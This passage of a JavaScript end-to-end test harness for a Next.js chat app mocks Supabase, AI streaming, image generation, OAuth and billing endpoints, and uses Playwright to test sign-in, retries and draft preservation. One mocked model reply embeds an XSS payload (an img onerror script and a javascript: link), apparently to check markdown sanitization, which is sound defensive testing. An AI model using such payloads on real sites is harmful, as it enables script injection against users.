        if (interruptedAttempts === 1) response.end(lines('Unfinished fixture text'));
        else response.end(lines(retriedAnswer) + 'data: [DONE]\n\n');
      } else if (question === unconfirmedPrompt) {
        unconfirmedAttempts++;
        response.end(lines(unconfirmedAnswer) + 'data: [DONE]\n\n');
      } else if (question === 'Stop the fixture reply') {
        stoppedAttempts++;
        if (stoppedAttempts === 1) {
          response.write(lines('Partial reply to discard.'));
          response.once('close', () => { providerStopped = true; });
        } else response.end(lines('Recovered stopped reply.') + 'data: [DONE]\n\n');
      }
      else if (question === 'Show formatted fixture') response.end(lines('# Formatted fixture\n\n**Important** and \x60inline\x60.\n\n- first item\n- second item\n\n~~~js\nconst answer = 42;\n~~~\n\n[Safe documentation](https://example.com/docs)\n\n| Item | Qty | Notes | Price | Status | Owner |\n| --- | ---: | --- | ---: | --- | --- |\n| Widget | 2 | **Ready** | $5 | Active | Team |\n\n<img src=x onerror=alert(1)> [unsafe](javascript:evil)') + 'data: [DONE]\n\n');
      else if (question === 'What does my file say?') response.end(lines('The file provides a tide pool schedule. [file:fixture.txt chunk:1]') + 'data: [DONE]\n\n');
      else if (question === 'Find today’s fixture news') response.end(lines('Fixture news [1].') + 'data: [DONE]\n\n');
      else if (question === 'Review the fixture project') response.end(lines('The fixture project has a review step. [1]') + 'data: [DONE]\n\n');
      else response.end(lines('A saved ') + lines('fixture reply.') + 'data: [DONE]\n\n');
      return;
    }
    if (pathname === '/fixture/bfl-submit' || pathname === '/fixture/bfl-poll') {
      if (request.headers['x-key'] !== 'fixture-image-token') { json({ message: 'Invalid fixture token' }, 401); return; }
      if (pathname === '/fixture/bfl-submit') {
        imageRequests.push(await readBody(request));
        json({ id: 'fixture-generation', polling_url: fixtureOrigin + '/fixture/bfl-poll' });
      } else {
        json({ status: 'Ready', result: { sample: fixtureOrigin + '/fixture/bfl-image' } });
      }
      return;
    }
    if (pathname === '/fixture/bfl-image') {
      response.writeHead(200, { 'content-type': 'image/png' }).end(imageBytes);
      return;
    }
    const signedImage = '/storage/v1/object/sign/generated-images/';
    if (pathname.startsWith(signedImage) && request.method === 'GET') {
      const bytes = imageStorage.get(pathname.slice(signedImage.length));
      if (url.searchParams.get('token') !== 'fixture-image-read' || !bytes) {
        json({ message: 'Image unavailable' }, 404); return;
      }
      response.writeHead(200, { 'content-type': 'image/png' }).end(bytes);
      return;
    }
    const userAuthorized = request.headers.authorization === 'Bearer ' + session.access_token;
    const adminAuthorized = request.headers.authorization === 'Bearer fixture-service-role';
    const imageUpload = '/storage/v1/object/generated-images/';
    if (pathname.startsWith(imageUpload) && request.method === 'POST' && adminAuthorized) {
      const parts = [];
      for await (const part of request) parts.push(part);
      const path = pathname.slice(imageUpload.length);
      imageStorage.set(path, Buffer.concat(parts));
      json({ Key: 'generated-images/' + path }, 201); return;
    }
    if (pathname.startsWith(signedImage) && request.method === 'POST' && (userAuthorized || adminAuthorized)) {
      json({ signedURL: pathname.slice('/storage/v1'.length) + '?token=fixture-image-read' }); return;
    }
    if (pathname === '/rest/v1/image_generations' && request.method === 'PATCH' && (userAuthorized || adminAuthorized)) {
      const image = imageGenerations.find(({ id }) => url.searchParams.get('id') === 'eq.' + id);
      if (image) Object.assign(image, await readBody(request));
      response.writeHead(204).end(); return;
    }
    if (pathname === '/rest/v1/rpc/project_workspace_run_file_ids' && adminAuthorized) {
      const body = await readBody(request);
      const workspace = workspaces.find(({ id, user_id }) => id === body.p_workspace_id && user_id === body.p_user_id);
      json(readableWorkspaceFiles(workspace)); return;
    }
    if (pathname === '/rest/v1/rpc/load_project_workspace_file_excerpts' && adminAuthorized) {
      const body = await readBody(request);
      const run = workspaceRuns.find((row) => row.id === body.p_run_id && row.lease_id === body.p_lease_id && row.state === 'running');
      const document = documents.find(({ id }) => run?.source_document_ids.includes(id));
      json(document ? [{ document_name: document.name, chunk_index: 0, excerpt: fixtureFileText }] : []); return;
    }
    if (['/rest/v1/rpc/queue_project_workspace_run', '/rest/v1/rpc/queue_project_workspace_run_from_step'].includes(pathname) && adminAuthorized) {
      const body = await readBody(request);
      const workspace = workspaces.find(({ id }) => id === body.p_workspace_id);
      assert.equal(body.p_user_id, user.id);
      const parent = workspaceRuns.find((run) => run.id === body.p_parent_run_id &&
        run.workspace_id === body.p_workspace_id && run.user_id === body.p_user_id);
      const checkpoint = body.p_parent_step
        ? parent?.steps[body.p_parent_step - 1] : parent?.steps.at(-1) ?? parent?.checkpoint;
      if (!workspace || (body.p_parent_run_id && !checkpoint)) {
        json({ code: 'P0002', message: 'Saved draft not found.' }, 404); return;
      }
      const sources = body.p_use_files ? readableWorkspaceFiles(workspace) : [];
      if (body.p_use_files && !sources.length) { json({ code: '22023', message: 'No usable project files.' }, 400); return; }
      const next = {
        id: randomUUID(), workspace_id: workspace.id, user_id: user.id,
        plan: subscription.plan, state: 'queued', attempts: 0, max_steps: subscription.plan === 'pro' ? 3 : 5,
        brief: { title: workspace.title, goal: workspace.goal, criteria: workspace.completion_criteria, requiredFiles: [...workspace.required_files] },
        steps: [], use_web_search: body.p_use_search, created_at: new Date().toISOString(),
        checkpoint: checkpoint ? structuredClone(checkpoint) : null,
        source_document_ids: sources,
        parent_run_id: parent?.id ?? null, parent_step: body.p_parent_step ?? null, feedback: body.p_feedback ?? '',
      };
      workspaceRuns.unshift(next);
      json(next, 201); return;
    }
    const scopedClaim = pathname === '/rest/v1/rpc/claim_project_workspace_run_scoped';
    if ((scopedClaim || pathname === '/rest/v1/rpc/claim_project_workspace_run') && adminAuthorized) {
      const scope = scopedClaim ? await readBody(request) : null;
      const run = workspaceRuns.find(({ id, user_id, state, retry_at }) =>
        (!scope || (scope.p_run_id === id && scope.p_user_id === user_id)) &&
        state === 'queued' && (!retry_at || Date.parse(retry_at) <= Date.now()));
      if (run) {
        run.state = 'running';
        run.retry_at = null;
        run.attempts += 1;
        run.lease_id = randomUUID();
        run.lease_until = new Date(Date.now() + 120_000).toISOString();
      }
      const single = request.headers.accept?.includes('vnd.pgrst.object');
      json(single ? (run ?? null) : (run ? [run] : [])); return;
    }
    if (pathname === '/rest/v1/project_workspace_runs' && request.method === 'PATCH' && adminAuthorized) {
      const row = workspaceRuns.find((run) => ['id', 'lease_id', 'state', 'user_id', 'updated_at'].every((field) => {
        const filter = url.searchParams.get(field);
        if (!filter) return true;
        if (filter.startsWith('in.(')) return filter.slice(4, -1).split(',').includes(run[field]);
        return filter === 'eq.' + run[field];
      }));
      if (row) Object.assign(row, await readBody(request));
      const single = request.headers.accept?.includes('vnd.pgrst.object');
      json(single ? (row ?? null) : (row ? [row] : [])); return;
    }
    if (pathname === '/rest/v1/rpc/launch_collaborative_workspace' && request.method === 'POST' && adminAuthorized) {
      const body = await readBody(request);
      assert.equal(body.p_user_id, user.id);
      teamLaunchRequests.push(body.p_launch_id);
      const replay = workspaces.find((item) => item.chat_launch_id === body.p_launch_id && item.user_id === user.id);
      if (replay) {
        json(replay, 201);
        return;
      }
      const conversationId = randomUUID();
      const updated_at = new Date().toISOString();
      const workspace = {
        id: randomUUID(), user_id: user.id, chat_launch_id: body.p_launch_id, conversation_id: conversationId,
        title: body.p_title, goal: body.p_goal, completion_criteria: body.p_criteria,
        updated_at, approved_run_id: null, approved_step: null, required_files: [], status: 'in_progress',
        web_search_enabled: false, run_web_search_default: false, run_files_default: false,
      };
      conversations.push({ id: conversationId, title: body.p_title, model: 'deepseek-chat', updated_at });
      workspaces.push(workspace);
      workspaceRuns.push({
        id: randomUUID(), workspace_id: workspace.id, user_id: user.id, plan: 'pro', state: 'queued',
        collaborative: true, attempts: 0, max_steps: 6, steps: [], last_error: null, created_at: updated_at,
        parent_run_id: null, parent_step: null, feedback: '', retry_at: null, lease_until: null, source_document_ids: [],
      });
      json({ code: 'XX000', message: 'Workspace was saved before the response failed' }, 500);
      return;
    }
    if (pathname === '/rest/v1/rpc/create_project_workspace_with_run_defaults' && request.method === 'POST' && adminAuthorized) {
      const body = await readBody(request);
      assert.equal(body.p_user_id, user.id);
      const conversation = { id: randomUUID(), title: body.p_title, model: 'deepseek-chat', updated_at: new Date().toISOString() };
      conversations.unshift(conversation);
      const workspace = { id: randomUUID(), user_id: user.id, conversation_id: conversation.id,
        title: body.p_title, goal: body.p_goal, completion_criteria: body.p_completion_criteria,
        web_search_enabled: body.p_web_search_enabled, required_files: body.p_required_files, status: 'in_progress',
        run_web_search_default: body.p_run_web_search_default, run_files_default: body.p_run_files_default,
        updated_at: new Date().toISOString(), approved_run_id: null, approved_step: null,
      };
      workspaces.unshift(workspace);
      json(workspace, 201); return;
    }
    if (pathname === '/rest/v1/project_workspaces' && request.method === 'PATCH' && adminAuthorized) {
      const workspace = workspaces.find((row) => url.searchParams.get('id') === 'eq.' + row.id &&
        url.searchParams.get('user_id') === 'eq.' + row.user_id &&
        (!url.searchParams.has('updated_at') || url.searchParams.get('updated_at') === 'eq.' + row.updated_at));
      if (workspace) Object.assign(workspace, await readBody(request));
      json(request.headers.accept?.includes('vnd.pgrst.object') ? (workspace ?? null) : (workspace ? [workspace] : [])); return;
    }
    if (pathname === '/rest/v1/subscriptions' && (userAuthorized || adminAuthorized)) {
      if (request.method === 'POST' && adminAuthorized) {
        const next = await readBody(request);
        assert.equal(next.user_id, user.id);
        if (!subscription || !request.headers.prefer?.includes('resolution=ignore-duplicates')) {
          subscription = { ...subscription, ...next };
        }
        response.writeHead(201).end();
      } else if (request.method === 'PATCH' && adminAuthorized) {
        const next = await readBody(request);
        assert.equal(url.searchParams.get('user_id'), 'eq.' + user.id);
        assert.equal(url.searchParams.get('stripe_customer_id'), 'is.null');
        if (subscription && !subscription.stripe_customer_id) Object.assign(subscription, next);
        response.writeHead(204).end();
      } else if (request.method === 'GET') {
        const filters = ['user_id', 'stripe_customer_id'].map((field) => [field, url.searchParams.get(field)]);
        const matched = subscription && filters.every(([field, condition]) => !condition ||
          condition === 'eq.' + (subscription[field] ?? (field === 'user_id' ? user.id : '')));
        const single = request.headers.accept?.includes('vnd.pgrst.object');
        json(single ? (matched ? subscription : null) : (matched ? [subscription] : []));
      } else json({ message: 'Unauthorized' }, 401);
      return;
    }
    if (!userAuthorized) { json({ message: 'Unauthorized' }, 401); return; }
    if (pathname === '/auth/v1/user') { json(user); return; }
    if (pathname === '/rest/v1/rpc/rank_document_chunks_v1') {
      const body = await readBody(request);
      assert.ok(Array.isArray(body.p_document_ids) && body.p_document_ids.length <= 8);
      assert.ok(typeof body.p_question === 'string' && body.p_question.length <= 700);
      if (!rankedRetrievalAvailable) {
        json({ code: 'PGRST202', message: 'Ranked RPC not yet available' }, 404); return;
      }
      // A transport fixture, not a simulation of PostgreSQL ranking: the
      // disposable database job independently verifies actual FTS and RLS.
      const allowed = new Set(documents.filter(doc => doc.user_id === user.id && doc.status === 'ready' &&
        body.p_document_ids.includes(doc.id)).map(doc => doc.id));
      const rows = chunks.filter(row => row.user_id === user.id && allowed.has(row.document_id));
      const priority = row => row.content.includes('outside candidate window marker') ? 2 :
        row.content.includes('ranked evidence marker') ? 1 : 0;
      json([...rows].sort((a,b) => priority(b) - priority(a) || a.chunk_index - b.chunk_index).slice(0,10)); return;
    }
    if (pathname === '/rest/v1/rpc/consume_message_quota') { quotaConsumes++; json({ allowed: true, plan: 'free' }); return; }
    const object = pathname.match(/^\/storage\/v1\/object\/(?:authenticated\/)?chatotl-files\/(.+)$/);
    if (object && request.method === 'POST') {
      const buffers = [];
      for await (const chunk of request) buffers.push(Buffer.from(chunk));
      let value = Buffer.concat(buffers);
      const type = request.headers['content-type'];
      if (type?.startsWith('multipart/form-data')) {
        const data = await new Response(value, { headers: { 'content-type': type } }).formData();
        const file = [...data.values()].find((item) => typeof item !== 'string');
        if (!file) { json({ message: 'Missing attachment' }, 400); return; }
        value = Buffer.from(await file.arrayBuffer());
      }
      storage.set(decodeURIComponent(object[1]), value);
      json({ Key: object[1] }, 201); return;
    }
    if (object && request.method === 'GET') {
      const file = storage.get(decodeURIComponent(object[1]));
      if (!file) { json({ message: 'Missing attachment' }, 404); return; }
      response.writeHead(200, { 'content-type': 'text/plain' }).end(file);
      return;
    }
    if (pathname === '/storage/v1/object/chatotl-files' && request.method === 'DELETE') {
      const body = await readBody(request);
      for (const name of body.prefixes) storage.delete(name);
      json([]); return;
    }
    const filter = (field) => url.searchParams.get(field)?.replace(/^eq\./, '');
    const matches = (field, value) => {
      const condition = filter(field);
      if (!condition) return true;
      if (condition.startsWith('in.(')) return condition.slice(4, -1).split(',').includes(value);
      return condition === value;
    };
    const select = (rows) => json(request.headers.accept?.includes('vnd.pgrst.object') ? (rows[0] ?? null) : rows);
    if (pathname === '/rest/v1/project_workspace_runs' && request.method === 'GET') {
      const runs = workspaceRuns.filter((row) => matches('id', row.id) && matches('workspace_id', row.workspace_id) &&
        matches('user_id', row.user_id) && matches('state', row.state));
      const overview = (url.searchParams.get('select') ?? '').includes('review_status:');
      select(overview
        ? runs.slice().sort((first, second) => Date.parse(second.created_at) - Date.parse(first.created_at)).map((run) => ({
          workspace_id: run.workspace_id, state: run.state, retry_at: run.retry_at ?? null,
          collaborative: run.collaborative ?? null, review_status: run.steps.at(-1)?.agentReview?.status ?? null,
          last_planning_phase: run.planning?.at(-1)?.phase ?? null,
        }))
        : runs);
      return;
    }
    if (pathname === '/rest/v1/project_workspaces' && request.method === 'GET') {
      select(workspaces.filter((row) => matches('id', row.id) &&
        matches('user_id', row.user_id) && matches('conversation_id', row.conversation_id)));
      return;
    }
    if (pathname === '/rest/v1/user_settings') {
      const readsIdeaButtons = (url.searchParams.get('select') ?? '').includes('chat_idea_buttons');
      if (request.method === 'GET') {
        if (readsIdeaButtons && !chatIdeaButtonsColumn) {
          json({ code: '42703', message: 'column user_settings.chat_idea_buttons does not exist' }, 400);
          return;
        }
        select([{
          user_id: user.id,
          system_instructions: personalInstructions,
          ...(readsIdeaButtons ? { chat_idea_buttons: chatIdeaButtons } : {}),
        }]);
      } else {
        const body = await readBody(request);
        if ('chat_idea_buttons' in body && !chatIdeaButtonsColumn) {
          json({ code: 'PGRST204', message: 'Missing chat_idea_buttons column' }, 400);
          return;
        }
        personalInstructions = body.system_instructions;
        if ('chat_idea_buttons' in body) chatIdeaButtons = body.chat_idea_buttons;
        response.writeHead(204).end();
      }
      return;
    }
    if (pathname === '/rest/v1/usage_monthly') { select([]); return; }
    if (pathname === '/rest/v1/conversations' && request.method === 'GET') {
      select(conversations.filter(({ id }) => matches('id', id))); return;
    }
    if (pathname === '/rest/v1/conversations' && request.method === 'POST') {
      const data = await readBody(request);
      const conversation = { ...data, id: randomUUID(), updated_at: new Date().toISOString() };
      conversations.unshift(conversation);
      json(conversation, 201); return;
    }
    if (pathname === '/rest/v1/conversations' && request.method === 'PATCH') {
      const conversation = conversations.find(row => row.id === filter('id') && matches('user_id', row.user_id) &&
        matches('title', row.title) && matches('archived', String(row.archived ?? false)));
      const update = await readBody(request);
      if (conversation) Object.assign(conversation, update);
      if (url.searchParams.has('select')) select(conversation ? [conversation] : []);
      else response.writeHead(204).end();
      return;
    }
    if (pathname === '/rest/v1/conversations' && request.method === 'DELETE') {
      conversations = conversations.filter(({ id }) => id !== filter('id'));
      messages = messages.filter(({ conversation_id }) => conversation_id !== filter('id'));
      response.writeHead(204).end(); return;
    }
    if (pathname === '/rest/v1/messages' && request.method === 'GET') {
      const latest = url.searchParams.get('created_at')?.replace(/^lte\./, '');
      const matching = messages.filter((row) => row.id !== unavailableIdeaReplyId &&
        matches('conversation_id', row.conversation_id) && matches('id', row.id) && matches('role', row.role) && matches('user_id', row.user_id) &&
        (!latest || Date.parse(row.created_at) <= Date.parse(latest)));
      select(url.searchParams.get('order') === 'created_at.desc' && url.searchParams.get('limit') === '1'
        ? matching.slice(-1) : matching);
      return;
    }
    if (pathname === '/rest/v1/messages' && request.method === 'POST') {
      const data = await readBody(request);
      if (data.content === 'Preserve my unsaved draft') { json({ message: 'Fixture database write failed' }, 500); return; }
      const rows = (Array.isArray(data) ? data : [data]).map((record) => ({
        id: randomUUID(), created_at: new Date().toISOString(), ...record,
      }));
      if (rows.some((row) => messages.some(({ id }) => id === row.id))) { json({ code: '23505', message: 'Duplicate reply' }, 409); return; }
      messages.push(...rows);
      if (data.role === 'assistant' && data.content === unconfirmedAnswer) {
        json({ message: 'Fixture reply saved without confirmation' }, 500);
        return;
      }
      if (Array.isArray(data)) {
        if (url.searchParams.has('select')) json(rows, 201);
        else response.writeHead(201).end();
      } else json(rows[0], 201);
      return;
    }
    if (pathname === '/rest/v1/documents') {
      if (request.method === 'POST') {
        const row = { ...await readBody(request), created_at: new Date().toISOString() };
        if (documents.some(doc => doc.id === row.id || doc.storage_path === row.storage_path)) {
          json({ code: '23505', message: 'Duplicate document' }, 409); return;
        }
        documents.push(row);
        if (url.searchParams.has('select')) json(row, 201);
        else response.writeHead(201).end();
      } else if (request.method === 'PATCH') {
        const rows = documents.filter(row => matches('id', row.id) && matches('user_id', row.user_id) && matches('status', row.status));
        const data = await readBody(request);
        rows.forEach(row => Object.assign(row, data));
        if (url.searchParams.has('select')) select(rows);
        else response.writeHead(204).end();
      } else if (request.method === 'DELETE') {
        documents = documents.filter(({ id }) => id !== filter('id'));
        chunks = chunks.filter(({ document_id }) => document_id !== filter('id'));
        linkedDocs = linkedDocs.filter(({ document_id }) => document_id !== filter('id'));
        response.writeHead(204).end();
      } else {
        const rows = documents.filter(row => matches('id', row.id) && matches('user_id', row.user_id) && matches('status', row.status));
        const race = registrationRace;
        if (race && filter('id') === race.id && race.reads < 2) {
          race.reads++;
          if (race.reads === 2) race.release();
          // Both registration requests observe the same empty snapshot.
          await Promise.race([race.gate, delay(5000)]);
        }
        select(rows);
      }
      return;
    }
    if (pathname === '/rest/v1/document_chunks') {
      if (request.method === 'POST') {
        const rows = await readBody(request);
        const ignore = request.headers.prefer?.includes('resolution=ignore-duplicates');
        if (!ignore && rows.some(row => chunks.some(saved => saved.document_id === row.document_id && saved.chunk_index === row.chunk_index))) {
          json({ code: '23505', message: 'Duplicate chunk' }, 409); return;
        }
        for (const row of rows) if (!chunks.some(saved => saved.document_id === row.document_id && saved.chunk_index === row.chunk_index)) chunks.push(row);
        response.writeHead(201).end();
      } else {
        let rows = chunks.filter(row => matches('document_id', row.document_id) && matches('user_id', row.user_id));
        if (url.searchParams.get('order') === 'chunk_index.asc,document_id.asc') {
          rows = [...rows].sort((a,b) => a.chunk_index - b.chunk_index || a.document_id.localeCompare(b.document_id));
        }
        const limit = url.searchParams.get('limit');
        if (limit) rows = rows.slice(0, Number(limit));
        select(rows);
      }
      return;
    }
    if (pathname === '/rest/v1/conversation_documents') {
      if (request.method === 'POST') {
        const data = await readBody(request);
        for (const row of Array.isArray(data) ? data : [data]) {
          if (!linkedDocs.some(saved => saved.document_id === row.document_id && saved.conversation_id === row.conversation_id)) linkedDocs.push(row);
        }
        response.writeHead(201).end();
      } else select(linkedDocs.filter(({ conversation_id }) => matches('conversation_id', conversation_id)));
      return;
    }
    if (pathname === '/rest/v1/context_fusions' && request.method === 'POST') {
      await readBody(request); json({ id: randomUUID() }, 201); return;
    }
    if (pathname === '/rest/v1/context_fusion_sources' && request.method === 'POST') {
      fusionSources.push(...await readBody(request)); response.writeHead(201).end(); return;
    }
    if (pathname === '/rest/v1/image_generations') {
      if (request.method === 'POST') {
        imageGenerations.push(await readBody(request));
        response.writeHead(201).end();
      } else select(imageGenerations.filter(({ conversation_id, status }) =>
        matches('conversation_id', conversation_id) && matches('status', status)));
      return;
    }
    json({ message: 'Unexpected fixture request' }, 404);
  } catch (error) {
    console.error(error);
    if (!response.headersSent) response.writeHead(500);
    response.end();
  }
});

await new Promise((resolve, reject) => {
  fixture.once('error', reject);
  fixture.listen(3101, '127.0.0.1', resolve);
});
const app = spawn(process.execPath, [
  '--import', fileURLToPath(new URL('./fixtures/redirect-web-search.mjs', import.meta.url)),
  '--import', fileURLToPath(new URL('./fixtures/redirect-stripe.mjs', import.meta.url)),
  'node_modules/next/dist/bin/next', 'start', '--hostname', '127.0.0.1', '--port', '3100',
], { stdio: 'inherit', env: {
  ...process.env, ...billingFixtureEnv, NEXT_PUBLIC_SITE_URL: appOrigin, AI_BASE_URL: fixtureOrigin, WEB_SEARCH_ENABLED: 'true',
  BRAVE_SEARCH_API_KEY: '', TAVILY_API_KEY: 'fixture-search-token', IMAGE_GENERATION_ENABLED: 'true', BFL_API_KEY: 'fixture-image-token', BFL_IMAGE_MODEL: 'flux-2-pro',
  SUPABASE_SERVICE_ROLE_KEY: 'fixture-service-role', PROJECT_WORKSPACES_ENABLED: 'true', PROJECT_RUNNER_ENABLED: 'true',
  DEEPSEEK_WORKSPACE_API_KEY: 'fixture-deepseek-workspace', CRON_SECRET: cronSecret,
} });

let browser;
try {
  for (let attempt = 0; ; attempt++) {
    assert.equal(app.exitCode, null);
    const response = await fetch(appOrigin, { signal: AbortSignal.timeout(1000) }).catch(() => null);
    if (response?.ok) break;
    assert.ok(attempt < 80, 'Next.js did not start.');
    await delay(250);
  }
  await mkdir(screenshotDir, { recursive: true });
  browser = webkitRecovery ? await webkit.launch() : await chromium.launch({ executablePath: process.env.CHROME_PATH, headless: true });
  // Next normalizes the local route-handler origin to localhost.
  const oauthOrigin = 'http://localhost:3100';
  const oauthContext = await browser.newContext();
  try {
    const start = async (next) => {
      const login = await oauthContext.request.get(oauthOrigin + '/auth/google?next=' + encodeURIComponent(next), { maxRedirects: 0 });
      assert.equal(login.status(), 307);
      const provider = new URL(login.headers().location);
      assert.equal(provider.origin, fixtureOrigin);
      assert.equal(provider.searchParams.get('provider'), 'google');
      const callback = new URL(provider.searchParams.get('redirect_to'));
      assert.equal(callback.origin, oauthOrigin);
      assert.equal(callback.searchParams.get('next'), next);
      const code = randomUUID();
      const challenge = provider.searchParams.get('code_challenge');
      assert.ok(challenge);
      oauthCodes.set(code, challenge);
      callback.searchParams.set('code', code);
      return callback.href;
    };
    const older = await start('/chat');
    const newer = await start('/settings');
    for (const [link, next] of [[older, '/chat'], [newer, '/settings']]) {
      const finish = await oauthContext.request.get(link, { maxRedirects: 0 });
      assert.equal(finish.status(), 307);
      assert.equal(finish.headers().location, oauthOrigin + next);
    }
    const replay = await oauthContext.request.get(older, { maxRedirects: 0 });
    assert.equal(replay.status(), 307);
    const retry = new URL(replay.headers().location);
    assert.equal(retry.pathname, '/auth');
    assert.equal(retry.searchParams.get('next'), '/chat');
    assert.match(retry.searchParams.get('error'), /Start a new Google sign-in/);
    console.log('Google callback passed for two overlapping PKCE attempts and an expired code.');
  } finally {
    await oauthContext.close();
  }

  for (const viewport of (webkitRecovery ? [{ width: 390, height: 844 }, { width: 844, height: 390 }] : [{ width: 1440, height: 900 }, { width: 320, height: 720 }])) {
    conversations = [];
    quotaConsumes = 0;
    workspaces = [];
    workspaceRuns = [];
    teamLaunchRequests = [];
    projectModelCalls = [];
    projectWasRateLimited = false;
    messages = [];
    interruptedAttempts = 0;
    unconfirmedAttempts = 0;
    stoppedAttempts = 0;
    providerStopped = false;
    unavailableIdeaReplyId = null;
    personalInstructions = '';
    chatIdeaButtons = true;
    chatIdeaButtonsColumn = true;
    searchQueries = [];
    documents = [];
    registrationRace = null;
    chunks = [];
    linkedDocs = [];
    fusionSources = [];
    storage.clear();
    imageStorage.clear();
    imageGenerations = [];
    imageRequests = [];
    subscription = null;
    billing = createBillingFixture(user);
    const context = await browser.newContext(webkitRecovery ? { ...devices['iPhone 13'], viewport, screen: viewport } : { viewport, permissions: ['clipboard-read', 'clipboard-write'] });
    const page = await context.newPage();
    if (!webkitRecovery && viewport.width < 768) {
      // Exercise the legacy WebKit code path using the existing Chromium fixture.
      await page.addInitScript(() => {
        const supports = CSS.supports.bind(CSS);
        CSS.supports = (...args) => args[0] === 'field-sizing' ? false : supports(...args);
        const install = () => {
          const style = document.createElement('style');
          style.textContent = '.chat-composer textarea { field-sizing: fixed !important; }';
          document.head.append(style);
        };
        if (document.head) install();
        else document.addEventListener('DOMContentLoaded', install, { once: true });
      });
    }
    const overviewRequests = [];
    page.on('request', request => {
      if (request.url().includes('/api/workspaces/runs?overview=true')) overviewRequests.push(request.url());
    });
    const errors = [];
    page.on('pageerror', (error) => errors.push(error.message));
    await page.goto(appOrigin + '/chat');
    await page.waitForURL(appOrigin + '/auth?next=%2Fchat');
    await page.getByLabel('Email', { exact: true }).fill(user.email);
    await page.getByLabel('Password', { exact: true }).fill('fixture-only-password');
    // Intercept before sign-in navigates to chat. A second navigation would
    // otherwise consume the first stalled request on the page being discarded.
    let releaseFiles;
    const filesGate = new Promise(resolve => { releaseFiles = resolve; });
    let fileAttempts = 0;
    let retryAllowed = false;
    let startedAt = 0;
    const stallFiles = async route => {
      if (route.request().method() !== 'GET') return route.fallback();
      fileAttempts++;
      if (retryAllowed) return route.fulfill({ status: 200, json: { documents: [] } });
      startedAt ||= performance.now();
      await filesGate;
      await route.fulfill({ status: 503, json: { error: 'Fixture file list unavailable' } }).catch(() => {});
    };
    await page.route('**/api/files', stallFiles);
    try {
      const filesStarted = page.waitForRequest(request => request.url() === appOrigin + '/api/files' && request.method() === 'GET', { timeout: 15_000 });
      await Promise.all([
        filesStarted,
        page.waitForURL(appOrigin + '/chat'),
        page.getByRole('button', { name: 'Sign in', exact: true }).click(),
      ]);
      await page.getByRole('button', { name: 'Plugins', exact: true }).and(page.locator('button:enabled')).waitFor();
      await page.getByRole('textbox', { name: 'Chat message' }).fill('Draft while files load');
      await page.getByRole('button', { name: 'Send message' }).and(page.locator('button:enabled')).waitFor();
      console.log(`Chat ready with file request stalled: ${Math.round(performance.now() - startedAt)} ms from file request at ${viewport.width}px.`);
      releaseFiles();
      const failure = page.getByText('Saved files could not be loaded. You can keep chatting.', { exact: true });
      await failure.waitFor();
      const retry = page.getByRole('button', { name: 'Retry files', exact: true });
      assert.equal(fileAttempts, 1, 'Exactly one file request before explicit retry.');
      retryAllowed = true;
      await retry.click();
      await retry.waitFor({ state: 'hidden' });
      assert.equal(fileAttempts, 2, 'Retry requests only the file listing again.');
      assert.equal(await failure.count(), 0);
      console.log('File list retry recovered without navigation or draft reset.');
      assert.equal(await page.getByRole('textbox', { name: 'Chat message' }).inputValue(), 'Draft while files load');
      await page.getByRole('button', { name: 'Send message' }).and(page.locator('button:enabled')).waitFor();
    } finally {
      releaseFiles();
      await page.unroute('**/api/files', stallFiles);
    }
    if (webkitRecovery) {
      await page.getByRole('textbox', { name: 'Chat message' }).fill('Draft preserved after retry');
      const attach = page.getByRole('button', { name: 'Attach a file', exact: true });
      const attachBox = await attach.boundingBox();
      const sendBox = await page.getByRole('button', { name: 'Send message', exact: true }).boundingBox();
      assert.ok(attachBox && sendBox && attachBox.width >= 44 && attachBox.height >= 44 && attachBox.x < sendBox.x);
      const nativePicker = page.waitForEvent('filechooser');
      await attach.tap();
      await nativePicker;
      assert.equal(await page.getByRole('dialog', { name: 'Plugins', exact: true }).isVisible(), false);
      console.log('Native attachment picker opens directly from left composer control at ' + viewport.width + 'px.');
      await page.getByRole('button', { name: 'Saved files', exact: true }).tap();
      const savedFiles = page.getByRole('dialog', { name: 'Saved files', exact: true });
      await savedFiles.getByText('No saved files yet. Use the + button to upload one.', { exact: true }).waitFor();
      await savedFiles.getByRole('button', { name: 'Done', exact: true }).tap();
      await savedFiles.waitFor({ state: 'hidden' });
      assert.equal(await page.getByRole('textbox', { name: 'Chat message' }).inputValue(), 'Draft preserved after retry');
      assert.equal(await page.evaluate(() => document.documentElement.scrollWidth > document.documentElement.clientWidth), false, 'Signed-in WebKit layout overflows');
      assert.deepEqual(errors, [], 'Signed-in WebKit runtime errors');
      await page.screenshot({ path: join(screenshotDir, 'signed-in-webkit-' + viewport.width + '.png') });
      console.log('Signed-in WebKit file recovery and draft preservation passed at ' + viewport.width + 'px.');
      // Seed synthetic snapshots into the existing local signed-in fixture.
      // No provider, production data, or live billing services are involved.
      subscription = { plan: 'pro', status: 'active' };
      const stamp = new Date().toISOString();
      const conversationId = randomUUID(), workspaceId = randomUUID();
      conversations.push({ id: conversationId, title: 'WebKit comparison fixture', model: 'deepseek-chat', updated_at: stamp });
      workspaces.push({ id: workspaceId, user_id: user.id, conversation_id: conversationId,
        title: 'WebKit comparison fixture', goal: 'Review a saved file', completion_criteria: 'Find edits',
        updated_at: stamp, approved_run_id: null, approved_step: null, required_files: [], status: 'in_progress',
        web_search_enabled: false, run_web_search_default: false, run_files_default: false });
      const before = Array.from({ length: 460 }, (_, i) => 'fixture line ' + (i + 1));
      const after = [...before];
      after[249] = 'fixture match alpha ' + 'long-token-'.repeat(180);
      after[429] = 'fixture match beta';
      const step = (content, label) => ({ summary: label, artifact: label, nextStep: '', readyForReview: true, sources: [],
        files: [{ path: 'src/index.js', content }], requiredFileChecks: [] });
      workspaceRuns.push({ id: randomUUID(), user_id: user.id, workspace_id: workspaceId, plan: 'pro', state: 'review',
        attempts: 2, max_steps: 3, brief: { title: 'WebKit comparison fixture', goal: 'Review a saved file', criteria: 'Find edits', requiredFiles: [] }, updated_at: stamp, steps: [step(before.join('\n'), 'Previous draft'), step(after.join('\n'), 'Saved draft')],
        last_error: null, created_at: stamp, parent_run_id: null, parent_step: null, feedback: '', retry_at: null,
        lease_until: null, source_document_ids: [], collaborative: false });
      await page.route('**/api/workspaces', route => route.fulfill({ status: 503, json: { error: 'fixture unavailable' } }), { times: 1 });
      await page.goto(appOrigin + '/workspaces');
      await page.getByRole('alert').filter({hasText:'Could not load your workspaces. Please try again.'}).waitFor();
      const retryWorkspaceLoad = page.getByRole('button', {name:'Retry loading workspaces',exact:true});
      await retryWorkspaceLoad.tap();
      await page.getByRole('heading', { name: 'WebKit comparison fixture', exact: true }).waitFor();
      await verifyProjectSearch(page);
